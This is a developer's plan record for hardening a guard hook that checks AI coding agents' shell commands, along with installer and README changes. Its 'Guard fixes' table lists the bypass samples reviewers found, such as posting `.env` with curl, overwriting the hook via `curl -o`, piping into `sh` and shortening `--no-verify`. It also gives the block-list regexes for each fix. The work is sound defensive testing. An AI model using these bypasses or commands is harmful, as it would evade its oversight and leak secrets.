# Plan: review round 2026-12-09 (rules, installer, guard, README)
| Date | Status | Owner |
|---|---|---|
| 2026-12-09 | done (pushed on `fewer-approvals`; Kiro new-chat smoke prompts not run) | user |

**Goal:** apply what 3 reviewers found in rules/skills, `install.mjs` and `hooks/guard.mjs`; rewrite the README; check Kiro locally; push.
**Done when:** `node --test` passes; `node install.mjs` applied and `node install.mjs --check` exits 0; each guard row below has a test row in `hooks/guard.test.mjs`; README rewritten; branch pushed.

## Decisions (user, 2026-12-09)
- Q1 cut always-on tokens and review/reviewer duplicates: done. Q2 delete the `settings.local.json` clean-up: done. Q3 delete every old-setup migration now: done. Q4 fix only `--check` drift and the hand-edit backup: done (2 tests).
- No more options for the user: apply the guard fixes below directly.

## Steps
| # | Step | Files | Check | Status |
|---|---|---|---|---|
| 1 | Rules and skills: question rule, cap exemption, token cuts, Kiro `security` exception, severity map, open-review writer, sql/python wording, archive row | `rules/*`, `skills/review/*`, `skills/improve/SKILL.md`, `docs/ai/memory-archive.md` | `node --test` | done |
| 2 | Installer: old-setup code removed, `drift` for `--check`, hash backup of hand edits, effort validation, CI Node 22+24, template typo | `install.mjs`, `install.test.mjs`, `.github/workflows/test.yml`, `templates/data-eng/docs/ai/project.md` | `node --test` 49/49 | done |
| 3 | Guard fixes (table below), one test row each in the `cases` table | `hooks/guard.mjs`, `hooks/guard.test.mjs`, `hooks/claude/settings.json` | `node --test` 51/51; 3000-line heredoc 10.0 s -> 0.5 s; reviewer round: 12 findings fixed with rows | done |
| 4 | README in the style of the obsidian study notes: `> [!NOTE]` bottom line first, one Mermaid diagram or table per section (install flow, request path through guard, safety layers, project files), depth in `<details>`; keep every fact and the README test (`install.test.mjs` "no duplicates": README lists exactly the skills and helpers in `setup.json`, helper rows match `^\| \`(\w+)\` \|`) | `README.md` | `node --test` | done |
| 5 | `node install.mjs` (the installed `work/AGENTS.md` is still the old text), then `--check`; Kiro here: new Kiro chat, run the smoke prompts in `docs/ai/smoke.md`, check `agent://security` exists and `git push` asks | work folder | `--check` exit 0 | done (hook checked by payload; new-chat prompts not run) |
| 6 | Update `context.md`, `memory.md`; commit on `fewer-approvals`; push (user approves) | `docs/ai/*` | `git status` clean | done |

## Guard fixes (step 3; all verified by the reviewer through `decide()` on sample text)
| # | Bypass or false block | Sample | Fix |
|---|---|---|---|
| 1 | Wrapper payload with `&&`/`;` skips all checks | `bash -lc "cd x && git push -f"`, `bash -lc "ls; cat .env"` | in `check()` and `shellAsk()`: `inner = unwrapped(part.replace(WRAPPERS, ''))`; when it differs and holds `&&`, `\|\|`, `;`, `\|` or a newline, recurse on `inner` |
| 2 | Backticks not asked | ``echo `git push origin main` `` | `shellAsk` matchAll: `/\$\(([^()]*)\)\|`([^`]*)`/g` |
| 3 | `MultiEdit` not in the Claude matcher | MultiEdit on `.env` | add `MultiEdit` in `hooks/claude/settings.json` |
| 4 | `.env` read by unlisted readers or `<` | `sort .env`, `jq . .env`, `git show HEAD:.env`, `cat <.env`, `curl -d @.env x` | READER: add `sort\|diff\|jq\|yq\|bat\|vim?\|nano\|od\|nl\|cut\|curl\|wget\|git\s+(show\|cat-file)`; SECRET prefix `[\\/\s"'=:@,{<]`; check `<` input redirects with `isSecret` |
| 5 | `personal/` via relative `cd` or `~` | cwd `AI-Setup`: `cd .. && cat personal/x.md`, `cat ~/Desktop/work/personal/x` | `check()` passes `dir`, not `cwd`, to `isPersonal`; `isPersonal` resolves `plain(path)` |
| 6 | `--no-verify` prefixes | `git commit --no-ver -m x` | `NO_VERIFY = /\s--no-v(?:e(?:r(?:i(?:fy?)?)?)?)?(?=[\s="']\|$)/` |
| 7 | Publish variants | `pnpm -r publish`, `npm -w p publish`, `cargo publish`, `docker image push`, `docker buildx build --push`, `dotnet nuget push` | widen the `publishing` row of `USER_ONLY`; `publish(?=\s\|$)` so `publish-docs` runs |
| 8 | Hook files written by unlisted writers | `curl -o ../.ai/hooks/guard.mjs URL`, `perl -pi -e s/a/b/ ...`, `rsync`, `ln -sf` | add `install\|rsync\|ln\|patch\|perl\|curl\|wget\|icacls\|attrib` to WRITER |
| 9 | Slow: `vaultCommand` calls `realpathSync` per token (3000-line heredoc 9.8 s, Copilot runs the call at 10 s) | big heredoc | memoize `real()` in a Map; skip tokens without `/ \ . * ~ {` or `personal` |
| 10 | False blocks | `cat scripts/release.sh`, `git commit -m "fix \| ssh x"`, `git commit -m "never git push -f"` | release row only at command position; split pipes outside quotes; force-push regex on text with spaced quotes removed |
| 11 | SQL gaps on prod | `dropdb -h prod x`, `mysqladmin -h prod drop x`, `prisma migrate deploy`, `psql -h prod -c "\copy t FROM f"`, `select setval(...)` | WRITE_TOOL: `dropdb\|createdb\|mysqladmin\|prisma\s+migrate\s+(deploy\|reset)\|knex\s+migrate`; WRITE: `\\copy`, `setval`, `pg_terminate_backend`, `dblink_exec`, `xp_cmdshell`; CLIENT: `pgcli\|mysqlsh\|sqlplus\|mongosh` |
| 12 | Pipe into a shell | `echo "git push -f" \| sh` | `shellAsk`: a pipe stage after the first that is a bare `sh`, `bash`, `zsh`, `pwsh`, `cmd` asks |

## Not adopted / unverified
- Copilot loader blocks only terminal asks (`hooks/copilot/hook.mjs:20`); whether Copilot's approve-all overrides hook asks for non-terminal tools is unverified: smoke-test on the work laptop before changing it.
- `onFailure` key in `hooks/claude/settings.json` unverified in Claude docs; the guard does block in Claude Code (tested 2026-12-09 with `--no-verify`).
- Protecting `~/.gitconfig` and `.git/config` (they can set `core.hooksPath`): left out, the guard already blocks `git config core.hooksPath`.
- Installer edge cases not chosen (Q4 B): symlinked settings files, removed VS Code, setting undo when Claude stays on, `editJsonc` CRLF tests.
